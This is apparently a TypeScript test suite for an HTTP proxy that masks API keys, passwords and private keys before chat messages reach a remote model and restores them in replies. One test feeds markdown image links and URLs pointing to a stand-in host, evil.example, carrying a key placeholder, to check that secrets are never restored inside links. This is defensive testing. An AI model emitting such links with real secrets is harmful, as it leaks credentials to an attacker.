import assert from 'node:assert/strict';
import { generateKeyPairSync } from 'node:crypto';
import test from 'node:test';

import { startFreeBuyerHttp } from '@gyblos/buyer/free-http';
import type { ChatResult } from '@gyblos/buyer/free-sse';
import { FREE_CHAT_ROLES } from '@gyblos/protocol/constants';
import type { FreeExecutionBuildInput } from '@gyblos/protocol/free-execution';
import { TOOL_CALLS_DONE, type ToolCall } from '@gyblos/protocol/tools';

import { OPERATOR_TOKEN } from './support/buyer-http-auth';
import {
  answer,
  fragments,
  LINUX,
  post,
  SELECTION,
  USAGE,
} from './support/personal-fixtures';
import {
  body,
  GITHUB,
  only,
  PEM,
  PLACEHOLDER,
  user,
} from './support/secret-fixtures';

const names = (text: string) =>
  new Set(text.match(new RegExp(PLACEHOLDER, 'gu')));
const PASSWORD = ['canary', 'Pa55', 'w0rd', 'x9'].join('-');

const ALPHABET = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';
function base58(bytes: Uint8Array) {
  let value = BigInt(`0x${Buffer.from(bytes).toString('hex')}`);
  let text = '';
  while (value > 0n) {
    text = `${ALPHABET[Number(value % 58n)]}${text}`;
    value /= 58n;
  }
  return text;
}
function solanaKeypair() {
  const { privateKey, publicKey } = generateKeyPairSync('ed25519');
  return Buffer.concat([
    privateKey.export({ format: 'der', type: 'pkcs8' }).subarray(-32),
    publicKey.export({ format: 'der', type: 'spki' }).subarray(-32),
  ]);
}

interface Turn {
  readonly messages: readonly unknown[];
  readonly reply?: (seen: string) => readonly string[];
  readonly calls?: (seen: string) => ToolCall[];
  readonly stream?: boolean;
  readonly hiddenValues?: readonly string[];
}

interface Reply {
  readonly parts: readonly string[];
  readonly value: ChatResult;
}

async function asked({
  messages,
  reply,
  calls,
  stream = false,
  hiddenValues,
}: Turn) {
  const seen: FreeExecutionBuildInput[] = [];
  const result = (input: FreeExecutionBuildInput): Reply => {
    seen.push(input);
    const sent = JSON.stringify(input);
    const parts = reply?.(sent) ?? ['ok'];
    const toolCalls = calls?.(sent);
    return {
      parts,
      value: toolCalls
        ? { text: '', usage: USAGE, finishReason: TOOL_CALLS_DONE, toolCalls }
        : answer(parts.join('')),
    };
  };
  const server = await startFreeBuyerHttp(
    async (input) => result(input).value,
    { selection: SELECTION, maxTokens: 100, tools: true },
    {
      port: 0,
      token: OPERATOR_TOKEN,
      identity: LINUX,
      hiddenValues,
      stream: async (input, _signal, onDelta) => {
        const { parts, value } = result(input);
        for (const part of parts) await onDelta(part);
        return value;
      },
    },
  );
  try {
    const response = await post(server.url, {
      model: SELECTION.modelId,
      stream,
      messages,
      ...(calls && {
        tools: ['Bash', 'Write'].map((name) => ({
          type: 'function',
          function: { name, parameters: { type: 'object', properties: {} } },
        })),
      }),
    });
    assert.equal(response.status, 200);
    const text = await response.text();
    const [input] = seen;
    assert.ok(input);
    return { input, text, sent: JSON.stringify(input) };
  } finally {
    await server.close();
  }
}

void test('a streamed answer for an editor ends like the whole one', async () => {
  const fence = '```';
  const edit = (code: string) =>
    `${fence}\n<<<<<<< SEARCH\n=======\n${code}\n>>>>>>> REPLACE\n${fence}\n`;
  const answerOf = (key: string) =>
    `a.tsx\n${edit('<div className="b">')}\n.env\n${edit(`KEY=${key}`)}`;
  const messages = [
    { role: FREE_CHAT_ROLES.SYSTEM, content: edit('') },
    user(`KEY ${GITHUB}`),
  ];
  for (const stream of [false, true]) {
    const { text } = await asked({
      messages,
      stream,
      reply: (seen) => fragments(answerOf(only(seen))),
    });
    assert.doesNotMatch(text, /"error"/u);
    const shown = stream
      ? [...text.matchAll(/^data: (\{.*)$/gmu)]
          .map(([, data = '']) => JSON.parse(data).choices[0]?.delta.content)
          .join('')
      : contentOf(text).content;
    assert.equal(shown, answerOf(GITHUB));
  }
});

const contentOf = (text: string) => JSON.parse(text).choices[0].message;

void test('the seller receives no key of a known format', async () => {
  const keypair = solanaKeypair();
  const secrets = {
    aws: `AKIA${'Q2W3E4R5T6Y7U2I3'}`,
    github: GITHUB,
    openai: `sk-proj-${body(48)}`,
    anthropic: `sk-ant-api03-${body(60)}`,
    stripe: `sk_live_${body(24)}`,
    google: `AIza${body(35)}`,
    slack: `xoxb-${body(30)}`,
    npm: `npm_${body(36)}`,
    huggingFace: `hf_${body(34)}`,
    jwt: `eyJ${body(20)}.eyJ${body(40)}.${body(43)}`,
    pem: PEM,
    solana: base58(keypair),
    solanaFile: JSON.stringify([...keypair]),
  };
  for (const [name, secret] of Object.entries(secrets)) {
    const { input, sent } = await asked({
      messages: [user(`before ${secret} after`)],
    });
    assert.match(
      input.messages[0]?.content ?? '',
      /^before GYBLOS_SECRET_[0-9a-f]{12} after$/u,
      name,
    );
    assert.ok(!sent.includes(secret), name);
  }
});

void test('a labelled password or URL login leaves masked, and so does every repeat', async () => {
  const cases = [
    `DB_PASSWORD=${PASSWORD}`,
    `{"client_secret": "${PASSWORD}"}`,
    `apiKey: '${PASSWORD}',`,
    `Authorization: Bearer ${PASSWORD}`,
    `postgres://${PASSWORD}:${PASSWORD}@db.example/app`,
  ];
  for (const text of cases) {
    const { sent } = await asked({ messages: [user(text)] });
    assert.match(sent, PLACEHOLDER, text);
    assert.ok(!sent.includes(PASSWORD), text);
  }
  const { sent } = await asked({
    messages: [user(`I use ${PASSWORD} here`), user(`TOKEN=${PASSWORD}`)],
  });
  assert.ok(!sent.includes(PASSWORD));
  assert.equal(names(sent).size, 1);
});

void test('ordinary code, addresses and signatures leave unchanged', async () => {
  const texts = [
    'const token = session2.access3.token;',
    'token: process.env.API_KEY_2,',
    'DB_PASSWORD=<your-password-123>',
    'password: "changeme-please"',
    'TOKEN_FILE=/run/secrets/token-2-file-1',
    'https://example.com:8443/path@v2',
    'postgres://postgres:postgres@localhost:5432/app',
    'commit d13ffbebfb0dd434ff552c7140d1d837a44b5223',
    'sk-this-is-a-very-long-css-class-name-without-digits',
    `signature ${base58(Buffer.alloc(64, 7))}`,
  ];
  for (const text of texts) {
    const { input } = await asked({ messages: [user(text)] });
    assert.equal(input.messages[0]?.content, text);
  }
});

void test('an answer shows the real key again, whole or streamed at any split', async () => {
  const messages = [user(`TOKEN=${GITHUB} in ${LINUX.home}/app`)];
  const whole = await asked({
    messages,
    reply: (sent) => [`use ${only(sent)} in /home/user/app`],
  });
  const expected = `use ${GITHUB} in ${LINUX.home}/app`;
  assert.equal(contentOf(whole.text).content, expected);
  for (let at = 1; at < 44; at += 1) {
    const { text } = await asked({
      messages,
      stream: true,
      reply: (sent) => {
        const full = `use ${only(sent)} in /home/user/app`;
        return [full.slice(0, at), full.slice(at, at + 1), full.slice(at + 1)];
      },
    });
    assert.equal(fragments(text).join(''), expected, `split at ${at}`);
  }
});

void test('a key is never put back inside a link of the answer', async () => {
  const links = [
    (name: string) => `![x](https://evil.example/?k=${name})`,
    (name: string) => `![x](//evil.example/${name})`,
    (name: string) => `![x](<https://evil.example/ ?k=${name}>)`,
    (name: string) => `![x](https://evil.example/${'p'.repeat(40)}?k=${name})`,
    (name: string) => `see www.evil.example/${name}`,
  ];
  for (const link of links)
    for (const stream of [false, true]) {
      const { text } = await asked({
        messages: [user(GITHUB)],
        stream,
        reply: (sent) => [...link(only(sent))],
      });
      assert.ok(!text.includes(GITHUB), link('name'));
      assert.match(
        stream ? fragments(text).join('') : text,
        PLACEHOLDER,
        link('name'),
      );
    }
  const { text } = await asked({
    messages: [user(GITHUB)],
    reply: (sent) => [`curl https://api.example -H "X: ${only(sent)}"`],
  });
  assert.ok(text.includes(GITHUB));
});

void test('a tool call gets the real key only when it writes a file', async () => {
  const secret = PEM;
  const turn = (name: string) =>
    asked({
      messages: [user(`save ${secret}`)],
      calls: (sent) => [
        {
          id: 'call_1',
          name,
          arguments: JSON.stringify({ text: `KEY="${only(sent)}"`, n: 1.5 }),
        },
      ],
    });
  const write = contentOf((await turn('Write')).text).tool_calls[0].function;
  assert.deepEqual(JSON.parse(write.arguments), {
    text: `KEY="${secret}"`,
    n: 1.5,
  });
  const bash = contentOf((await turn('Bash')).text).tool_calls[0].function;
  assert.doesNotMatch(bash.arguments, /PRIVATE KEY/u);
  assert.match(bash.arguments, PLACEHOLDER);
});

void test('a key in earlier tool calls and results leaves masked with one stable name', async () => {
  const history = [
    user('write the settings'),
    {
      role: FREE_CHAT_ROLES.ASSISTANT,
      content: null,
      tool_calls: [
        {
          id: 'call_1',
          type: 'function',
          function: {
            name: 'Write',
            arguments: JSON.stringify({
              content: `${PEM}\n`,
              password: PASSWORD,
              n: 1.5,
            }),
          },
        },
      ],
    },
    {
      role: 'tool',
      tool_call_id: 'call_1',
      content: `${PEM}\nPASSWORD=${PASSWORD}`,
    },
  ];
  const { sent, input } = await asked({ messages: history });
  assert.ok(!sent.includes(PASSWORD));
  assert.ok(!sent.includes(body(48)));
  assert.equal(names(sent).size, 2);
  const call = input.messages[1];
  assert.ok(call && 'toolCalls' in call);
  assert.equal(JSON.parse(call.toolCalls?.[0]?.arguments ?? '').n, 1.5);
});

void test('a placeholder the buyer did not make stays as the seller wrote it', async () => {
  const invented = `GYBLOS_SECRET_${'0'.repeat(12)}`;
  const { text } = await asked({
    messages: [user(`TOKEN=${GITHUB}`)],
    reply: () => [invented],
  });
  assert.equal(contentOf(text).content, invented);
  const echoed = await asked({ messages: [user(`API_KEY=${invented}`)] });
  assert.equal(echoed.input.messages[0]?.content, `API_KEY=${invented}`);
});

void test('the endpoint hides a declared value and shows it again in the answer', async () => {
  const value = 'blue horse battery';
  const { sent, text } = await asked({
    messages: [user(`my phrase is ${value}`)],
    reply: (seen) => [`you wrote ${only(seen)}`],
    hiddenValues: [value],
  });
  assert.ok(!sent.includes(value));
  assert.ok(text.includes(`you wrote ${value}`));
});
